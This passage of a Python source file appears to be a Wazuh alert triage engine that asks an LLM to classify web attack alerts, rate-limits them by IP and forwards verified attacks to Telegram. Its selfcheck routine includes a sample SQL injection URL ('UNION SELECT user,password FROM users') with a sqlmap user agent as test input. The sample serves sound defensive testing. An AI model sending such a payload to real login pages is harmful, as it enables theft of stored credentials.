        if len(q) >= LLM_BUDGET_N:
            return False
        q.append(now)
        return True

    def _rate_ok(self, ip):
        """Max RATE_N verified alerts per source IP per RATE_WINDOW seconds (flood protection)."""
        now = time.time()
        rl = self.__dict__.setdefault("_rl", {})
        ent = rl.setdefault(ip, {"ts": deque(), "sup": 0})
        while ent["ts"] and now - ent["ts"][0] > RATE_WINDOW:
            ent["ts"].popleft()
        if len(ent["ts"]) >= RATE_N:
            ent["sup"] += 1
            return False, 0
        ent["ts"].append(now)
        sup, ent["sup"] = ent["sup"], 0
        return True, sup

    def emit_verified(self, ctx, res):
        rec = {"ai_triage": {
            "source": "ai_triage_engine", "verdict": res["verdict"], "score": res["score"],
            "summary": res["summary"], "decided_by": res["decided_by"],
            "src_ip": ctx["srcip"], "method": ctx["method"], "url": ctx["url"][:500],
            "http_status": ctx["status"], "endpoint_criticality": ctx["crit"],
            "payload_class": ctx["payload_class"], "threat_intel": ctx["ioc"] or "",
            "alerts_last_10m": ctx["alerts_10m"], "orig_rule_id": ctx["rule_id"],
            "orig_rule_level": ctx["level"], "orig_rule_desc": ctx["rule_desc"][:200],
            "orig_alert_id": ctx["alert_id"], "orig_timestamp": ctx["timestamp"],
        }}
        append_line(VERIFIED_LOG, rec)
        a = rec["ai_triage"]
        esc = lambda s: html.escape(str(s))
        text = (
            "<b>AI-VERIFIED CRITICAL ATTACK</b> (score %d/10)\n"
            "<b>Summary:</b> %s\n"
            "<b>Source:</b> %s%s\n"
            "<b>Target:</b> %s %s (HTTP %s)\n"
            "<b>Wazuh rule:</b> %s (level %s) %s\n"
            "<b>Class:</b> %s | <b>Endpoint:</b> %s | <b>Decided by:</b> %s"
        ) % (a["score"], esc(a["summary"]), esc(a["src_ip"]),
             (" (IOC: %s)" % esc(a["threat_intel"])) if a["threat_intel"] else "",
             esc(a["method"]), esc(a["url"][:200]), esc(a["http_status"] or "-"),
             esc(a["orig_rule_id"]), esc(a["orig_rule_level"]), esc(a["orig_rule_desc"][:100]),
             esc(a["payload_class"]), esc(a["endpoint_criticality"]), esc(a["decided_by"]))
        if ctx.get("_suppressed"):
            text += "\n<i>(+%d similar alerts from this IP were rate-limited)</i>" % ctx["_suppressed"]
        priority = 0 if ctx.get("ioc") else (1 if res["score"] >= 10 else 5)
        telegram_send(self.cfg, text, priority=priority)

    def handle_line(self, raw):
        raw = raw.strip()
        if not raw:
            return
        try:
            alert = json.loads(raw)
        except ValueError:
            return
        ctx = self.build_context(alert)
        if ctx is None:
            return
        self.stats["in_scope"] += 1
        self.finish(ctx, self.decide(ctx))

    # --- housekeeping -----------------------------------------------------
    def prune(self):
        now = time.time()
        for k in [k for k, v in self.__dict__.get("camp", {}).items() if now - v["ts"] > self.cfg.dedup_window]:
            del self.camp[k]
        for ip in [ip for ip, q in self.__dict__.get("_llmq", {}).items() if not q or now - q[-1] > 600]:
            del self._llmq[ip]
        for k in [k for k, v in self.cache.items() if now - v["ts"] > self.cfg.dedup_window]:
            del self.cache[k]
        for ip in [ip for ip, dq in self.recent.items() if not dq or now - dq[-1][0] > 600]:
            del self.recent[ip]

    def save_state(self):
        if not self.tail:
            return
        try:
            tmp = STATE_PATH + ".tmp"
            with open(tmp, "w") as fh:
                json.dump({"inode": self.tail.inode, "offset": self.tail.offset}, fh)
            os.replace(tmp, STATE_PATH)
        except OSError as exc:
            log.error("cannot save state: %s", exc)

    def log_stats(self):
        self.prune()
        log.info("stats %s | backlog_kb=%s cache=%d", dict(self.stats),
                 self.tail.backlog_kb() if self.tail else "-", len(self.cache))

    def run(self):
        try:
            with open(STATE_PATH) as fh:
                saved = json.load(fh)
        except (OSError, ValueError):
            saved = None
        self.tail = Tailer(ALERTS_JSON, saved, self.args.from_start)
        if self.cfg.startup_notice and not self.cfg.shadow:
            telegram_send(self.cfg, "<b>AI Triage Engine started</b> - monitoring Wazuh alerts "
                                    "(verified attacks score &gt;= %d will be sent here)." % self.cfg.verify_min_score)
        self.warmup()
        last_save = last_stats = last_warm = time.time()
        log.info("engine running (min_level=%d verify_min_score=%d fast_drop=%s)",
                 self.cfg.min_level, self.cfg.verify_min_score, self.cfg.fast_drop)
        while not self.stop:
            line = self.tail.poll()
            if line is None:
                time.sleep(0.5)
            else:
                try:
                    self.handle_line(line)
                except Exception:
                    log.exception("failed to process one alert, continuing")
            now = time.time()
            if line is None and now - last_warm > 240:
                self.warmup()
                last_warm = time.time()
            if now - last_save > 5:
                self.save_state()
                last_save = now
            if now - last_stats > 60:
                self.log_stats()
                last_stats = now
        self.save_state()
        log.info("engine stopped")

    def warmup(self):
        try:
            self.ask_llm({'rule_id':'0','level':0,'rule_desc':'warmup','payload_class':'other','method':'GET',
                          'path':'/','query':'','status':'200','ua':'warmup','ioc':None,'alerts_10m':0,
                          'distinct_10m':0,'crit':'low','log_excerpt':''})
            log.info('LLM warm-up ok')
        except Exception as exc:
            log.warning('LLM warm-up failed: %s', exc.__class__.__name__)

    # --- CLI helpers ------------------------------------------------------
    def replay(self, n):
        size = os.path.getsize(ALERTS_JSON)
        with open(ALERTS_JSON, "rb") as fh:
            fh.seek(max(0, size - 8 * 1024 * 1024))
            lines = fh.read().decode("utf-8", "replace").splitlines()
        ctxs = []
        for line in lines[1:]:
            try:
                ctx = self.build_context(json.loads(line))
            except ValueError:
                continue
            if ctx:
                ctxs.append(ctx)
        for ctx in ctxs[-n:]:
            res = self.decide(ctx)
            route = self.finish(ctx, res, emit=False)
            print("%-6s L%-2d %-15s %-3s %-45s -> %-14s %2d %-9s %-20s %s" % (
                ctx["rule_id"], ctx["level"], ctx["srcip"], ctx["status"] or "-", ctx["path"][:45],
                res["verdict"], res["score"], route, res["decided_by"], res["summary"]))
        return 0

    def selfcheck(self):
        def fake(url, status, ua, rid="100111", level=12, groups=("sql_injection",)):
            return {"id": "selfcheck", "timestamp": "", "rule": {"id": rid, "level": level,
                    "description": "SQL Injection returned HTTP 200 (possible success)", "groups": list(groups)},
                    "data": {"srcip": "198.51.100.7", "url": url, "id": status, "protocol": "GET"},
                    "full_log": '198.51.100.7 - - [x] "GET %s HTTP/1.1" %s 100 "-" "%s"' % (url, status, ua)}
        samples = [
            fake("/shop/search.php?q=how+to+select+a+laptop+from+store", "200", "Mozilla/5.0"),
            fake("/login.php?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users--%20-", "200", "sqlmap/1.8"),
        ]
        ok = True
        for alert in samples:
            ctx = self.build_context(alert)
            t0 = time.time()
            try:
                res = self.ask_llm(ctx)
                print("%-14s %2d  (%.0fs)  %s" % (res["verdict"], res["score"], time.time() - t0, res["summary"]))
            except Exception as exc:
                ok = False
                print("LLM call failed: %s: %s" % (exc.__class__.__name__, exc))
        print("telegram configured:", bool(self.cfg.tg_token and self.cfg.tg_chat))
        return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser(description="Wazuh AI alert triage engine")
    ap.add_argument("--selfcheck", action="store_true", help="test the LLM with 2 sample alerts (no side effects)")
    ap.add_argument("--replay", type=int, metavar="N", help="classify the last N in-scope alerts (read-only)")
    ap.add_argument("--from-start", action="store_true", help="first start: read alerts.json from the beginning")
    args = ap.parse_args()
    logging.basicConfig(level=logging.INFO, stream=sys.stdout,
                        format="%(asctime)s %(levelname)s %(message)s")
    load_env()
    engine = Engine(Config(), args)
    if args.selfcheck:
        return engine.selfcheck()
    if args.replay:
        return engine.replay(args.replay)
    for sig in (signal.SIGTERM, signal.SIGINT):
        signal.signal(sig, lambda *_: setattr(engine, "stop", True))
    engine.run()
    return 0


if __name__ == "__main__":
    sys.exit(main())
